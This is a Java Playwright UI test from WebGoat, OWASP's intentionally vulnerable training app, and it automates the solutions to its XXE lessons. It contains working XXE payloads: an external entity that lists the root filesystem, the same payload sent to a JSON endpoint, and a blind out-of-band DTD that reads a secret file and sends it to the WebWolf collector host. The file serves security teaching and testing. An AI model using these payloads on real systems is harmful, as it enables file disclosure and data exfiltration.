/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;
import static org.assertj.core.api.Assertions.assertThat;

import com.microsoft.playwright.Browser;
import com.microsoft.playwright.Page;
import com.microsoft.playwright.options.FilePayload;
import java.nio.charset.StandardCharsets;
import java.util.regex.Pattern;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.helpers.Authentication;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;
import org.owasp.webgoat.playwright.webgoat.helpers.Navigation;

class XXELessonUITest extends PlaywrightTest {

  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    lesson = new AssignmentPage(Authentication.sylvester(browser));
    lesson.openReset("XXE");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
  }

  private static final String LIST_ROOT =
      "<?xml version=\"1.0\"?><!DOCTYPE comment [<!ENTITY root SYSTEM \"%s\">]>"
              .formatted(
                  System.getProperty("os.name").startsWith("Windows") ? "file:///C:/" : "file:///")
          + "<comment><text>&root;</text></comment>";

  @Test
  @DisplayName("an XML entity lists the root directory")
  void simpleXxe() throws Exception {
    lesson.goToPage(4);
    var comments = lesson.getVisibleLessonPage().locator("#commentsListSimple");
    post("A normal comment");
    assertThat(comments).containsText("A normal comment");
    lesson.assertNotSolved(4);

    try (var proxy =
        lesson.changeRequestBody("**/xxe/simple", "application/xml", LIST_ROOT)) {
      lesson.getPage().waitForResponse("**/xxe/simple", () -> post("attack"));
    }

    lesson.assertSolved(4);
  }

  @Test
  @DisplayName("a JSON endpoint also accepts XML")
  void changeContentType() throws Exception {
    lesson.goToPage(7);
    post("A JSON comment");
    assertThat(lesson.getVisibleLessonPage().locator("#commentsListContentType"))
        .containsText("A JSON comment");
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(7);

    try (var proxy =
        lesson.changeRequestBody("**/xxe/content-type", "application/xml", LIST_ROOT)) {
      lesson.getPage().waitForResponse("**/xxe/content-type", () -> post("attack"));
    }

    lesson.assertSolved(7);
  }

  @Test
  @DisplayName("WebWolf receives the secret file from the path on the page")
  void blindXxe() throws Exception {
    lesson.goToPage(11);
    var path =
        lesson
            .getVisibleLessonPage()
            .locator("table.tableblock tbody td")
            .last()
            .textContent()
            .trim();
    post("A normal comment");
    assertThat(lesson.getVisibleLessonPage().locator("#commentsListBlind"))
        .containsText("A normal comment");
    lesson.assertNotSolved(11);

    var dtd =
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?><!ENTITY %% file SYSTEM \"file:%s\">"
            + "<!ENTITY %% all \"<!ENTITY send SYSTEM '%s?text=%%file;'>\">%%all;";
    var webWolf = lesson.getPage().context().newPage();
    Navigation.navigate(webWolf, webWolfURL("files"));
    webWolf
        .locator("input[type=file]")
        .setInputFiles(
            new FilePayload(
                "blind.dtd",
                "application/xml-dtd",
                dtd.formatted(path, webWolfURL("landing")).getBytes(StandardCharsets.UTF_8)));
    webWolf.getByText("Upload files").click();
    assertThat(webWolf.getByText("blind.dtd", exact())).isVisible();

    var proxy =
        lesson.changeRequestBody(
            "**/xxe/blind",
            "application/xml",
            "<?xml version=\"1.0\"?><!DOCTYPE comment [<!ENTITY %% remote SYSTEM \"%s\">%%remote;]>"
                    .formatted(
                        webWolfURL(
                            "files/%s/blind.dtd".formatted(Authentication.getSylvester().name())))
                + "<comment><text>test&send;</text></comment>");
    try (proxy) {
      lesson.getPage().waitForResponse("**/xxe/blind", () -> post("attack"));
    }

    Navigation.navigate(webWolf, webWolfURL("requests"));
    var requests = webWolf.locator("body").textContent().replace("%20", " ");
    var secret = Pattern.compile("WebGoat 8\\.0 rocks\\.\\.\\. \\(\\w{10}\\)").matcher(requests);
    assertThat(secret.find()).as("secret from %s in WebWolf", path).isTrue();
    var value = secret.group();
    while (secret.find()) {
      value = secret.group();
    }
    webWolf.close();

    post(value);
    lesson.assertSolved(11);
  }

  private Page.GetByTextOptions exact() {
    return new Page.GetByTextOptions().setExact(true);
  }

  private void post(String comment) {
    lesson.getVisibleLessonPage().getByPlaceholder("Add a comment").fill(comment);
    lesson.button("Submit").click();
  }
}
